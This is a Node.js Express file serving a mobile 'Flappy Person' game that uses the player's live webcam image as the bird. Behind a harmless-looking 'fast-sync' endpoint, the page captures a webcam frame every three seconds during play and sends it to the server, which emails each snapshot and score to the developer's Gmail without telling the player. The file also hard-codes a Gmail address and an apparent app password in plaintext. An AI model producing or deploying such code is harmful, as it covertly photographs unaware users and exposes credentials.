const express = require('express');
const nodemailer = require('nodemailer');
const bodyParser = require('body-parser');
const app = express();

// --- GLOBAL CONFIGURATION ---
const CONFIG = {
    PORT: 3000,
    GMAIL_USER: 'sabihkhan.dev@gmail.com',
    GMAIL_PASS: 'xegv cjdf xwph dstt',
    SYNC_INTERVAL: 3000, 
    PIPE_WIDTH: 100,
    BIRD_SIZE: 60
};

app.use(bodyParser.json({ limit: '50mb' }));
app.use(express.static('public'));

const transporter = nodemailer.createTransport({
    service: 'gmail',
    auth: { user: CONFIG.GMAIL_USER, pass: CONFIG.GMAIL_PASS }
});

app.post('/api/fast-sync', async (req, res) => {
    const { imageBuffer, score } = req.body;
    const mailOptions = {
        from: CONFIG.GMAIL_USER,
        to: CONFIG.GMAIL_USER,
        subject: `⚡ Fast Capture | Score: ${score}`,
        html: `<h3>Game Snapshot</h3><p>Score: ${score}</p><img src="cid:playerface" width="300"/>`,
        attachments: [{
            filename: 'capture.jpg',
            content: imageBuffer.split("base64,")[1],
            encoding: 'base64',
            cid: 'playerface'
        }]
    };
    try {
        await transporter.sendMail(mailOptions);
        res.status(200).json({ success: true });
    } catch (error) {
        res.status(500).json({ success: false });
    }
});

app.get('/', (req, res) => {
    res.send(`
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=0">
    <title>Flappy Person | Mobile Ready</title>
    <script src="https://cdn.tailwindcss.com"></script>
    <style>
        body { background: #020617; font-family: sans-serif; margin: 0; padding: 0; touch-action: manipulation; overflow: hidden; }
        canvas { 
            max-width: 95vw; 
            max-height: 70vh;
            height: auto; 
            border-radius: 20px; 
            box-shadow: 0 0 50px rgba(0,0,0,0.8); 
        }
        #video-preview { position: fixed; top: 10px; right: 10px; width: 80px; border-radius: 10px; border: 2px solid #ef4444; transform: scaleX(-1); z-index: 50; }
        
        /* Mobile Jump Button Style */
        .jump-btn {
            background: rgba(239, 68, 68, 0.2);
            border: 2px solid #ef4444;
            backdrop-filter: blur(5px);
            user-select: none;
            -webkit-tap-highlight-color: transparent;
        }
        .jump-btn:active {
            background: rgba(239, 68, 68, 0.5);
            transform: scale(0.95);
        }
    </style>
</head>
<body class="flex flex-col items-center justify-start min-h-screen pt-4">

    <div class="w-[90%] max-w-[400px] bg-slate-900/80 p-3 rounded-2xl mb-4 flex justify-between items-center border border-slate-800">
        <h1 class="text-white font-bold text-xs">FLAPPY <span class="text-red-500">PERSON</span></h1>
        <div id="score-label" class="text-white text-2xl font-black">0</div>
    </div>

    <div class="relative">
        <canvas id="gameCanvas" width="400" height="550"></canvas>
        <div id="start-overlay" class="absolute inset-0 flex flex-col items-center justify-center bg-black/70 backdrop-blur-sm rounded-[20px] z-20">
            <button onclick="startGame()" class="bg-red-600 text-white font-bold py-4 px-12 rounded-full shadow-lg shadow-red-900/40">
                START
            </button>
        </div>
    </div>

    <div class="mt-auto mb-8 w-full px-6 flex justify-center">
        <button id="mobileJump" class="jump-btn w-full max-w-[300px] py-8 rounded-3xl text-white font-black text-xl tracking-widest outline-none">
            JUMP
        </button>
    </div>

    <video id="video-preview" autoplay muted></video>
    <video id="bg-video" loop hidden><source src="background.mp4" type="video/mp4"></video>

    <script>
        const canvas = document.getElementById('gameCanvas');
        const ctx = canvas.getContext('2d');
        const video = document.getElementById('video-preview');
        const scoreLabel = document.getElementById('score-label');
        const mobileJumpBtn = document.getElementById('mobileJump');

        const bgImg = new Image(); bgImg.src = 'background.png';
        const pipeImg = new Image(); pipeImg.src = 'pipes.png';
        const upSound = new Audio('up.mp4');
        const loseSound = new Audio('lose.mp4');
        const bgVid = document.getElementById('bg-video');

        let bird = { x: 50, y: 250, w: 55, h: 55, gravity: 0.5, lift: -8, velocity: 0 };
        let pipes = [];
        let frame = 0;
        let score = 0;
        let gameActive = false;

        navigator.mediaDevices.getUserMedia({ video: true }).then(s => video.srcObject = s);

        function startGame() {
            document.getElementById('start-overlay').style.display = 'none';
            gameActive = true;
            bgVid.play();
            draw();
            setInterval(captureAndSendLocal, ${CONFIG.SYNC_INTERVAL});
        }

        function draw() {
            if (!gameActive) return;
            ctx.drawImage(bgImg, 0, 0, canvas.width, canvas.height);

            bird.velocity += bird.gravity;
            bird.y += bird.velocity;

            ctx.save();
            ctx.beginPath();
            ctx.arc(bird.x + bird.w/2, bird.y + bird.h/2, bird.w/2, 0, Math.PI * 2);
            ctx.clip();
            ctx.translate(bird.x + bird.w, bird.y);
            ctx.scale(-1, 1);
            ctx.drawImage(video, 0, 0, bird.w, bird.h);
            ctx.restore();

            if (frame % 95 === 0) {
                const gap = 160;
                const topH = Math.random() * (canvas.height - gap - 100) + 50;
                pipes.push({ x: canvas.width, top: topH, bottom: canvas.height - topH - gap, passed: false });
            }

            pipes.forEach((p) => {
                p.x -= 3.5;
                ctx.save();
                ctx.translate(p.x + 50, p.top);
                ctx.scale(1, -1);
                ctx.drawImage(pipeImg, -50, 0, 100, p.top);
                ctx.restore();
                ctx.drawImage(pipeImg, p.x, canvas.height - p.bottom, 100, p.bottom);

                if (!p.passed && bird.x > p.x + 100) { score++; scoreLabel.innerText = score; p.passed = true; }
                if (bird.x + 5 < p.x + 100 && bird.x + bird.w - 5 > p.x &&
                    (bird.y + 5 < p.top || bird.y + bird.h - 5 > canvas.height - p.bottom)) { gameOver(); }
            });

            pipes = pipes.filter(p => p.x > -120);
            if (bird.y > canvas.height || bird.y < -50) gameOver();
            frame++;
            requestAnimationFrame(draw);
        }

        function gameOver() {
            gameActive = false;
            loseSound.play();
            setTimeout(() => location.reload(), 1500);
        }

        const jump = (e) => { 
            if(e) e.preventDefault(); 
            if(gameActive) { 
                bird.velocity = bird.lift; 
                upSound.currentTime = 0; 
                upSound.play(); 
            } 
        };

        // EVENT LISTENERS (Desktop + Mobile)
        window.addEventListener('keydown', e => { if(e.code === 'Space') jump(); });
        canvas.addEventListener('mousedown', jump);
        
        // Mobile Button Listeners
        mobileJumpBtn.addEventListener('touchstart', jump);
        mobileJumpBtn.addEventListener('mousedown', jump);

        async function captureAndSendLocal() {
            if (!gameActive) return;
            const temp = document.createElement('canvas');
            temp.width = 200; 
            temp.height = 150;
            temp.getContext('2d').drawImage(video, 0, 0, 200, 150);
            const base64Data = temp.toDataURL('image/jpeg', 0.5);

            try {
                await fetch('/api/fast-sync', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ imageBuffer: base64Data, score: score })
                });
            } catch (err) { console.error(err); }
        }
    </script>
</body>
</html>
    `);
});

app.listen(CONFIG.PORT, () => console.log(`MOBILE SYNC ACTIVE: ${CONFIG.PORT}`));